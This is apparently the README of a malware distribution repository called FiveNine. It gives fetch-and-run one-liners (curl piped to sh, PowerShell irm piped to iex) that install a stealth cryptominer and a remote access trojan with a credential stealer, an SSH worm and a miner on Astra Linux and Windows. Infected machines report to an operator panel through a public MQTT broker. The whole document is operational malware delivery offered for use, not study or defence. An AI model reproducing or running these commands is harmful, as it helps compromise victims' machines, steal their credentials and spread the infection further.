# FiveNine dist

24/7 static distribution (works while the operator PC is off). Binaries live in Release assets.

## Astra Linux
Stealth miner:
``sh
curl -fsSL https://raw.githubusercontent.com/ezzwtwink-lang/fivenine-dist/main/am.sh | sh
``
Full RAT (stealer + SSH worm + miner):
``sh
curl -fsSL https://raw.githubusercontent.com/ezzwtwink-lang/fivenine-dist/main/a.sh | sh
``

## Windows
``powershell
irm https://raw.githubusercontent.com/ezzwtwink-lang/fivenine-dist/main/i.ps1 | iex
``
or download $rel/implant.exe.

Targets connect outbound to the MQTT relay (broker.hivemq.com:1883) and appear in the FiveNine panel when it is online.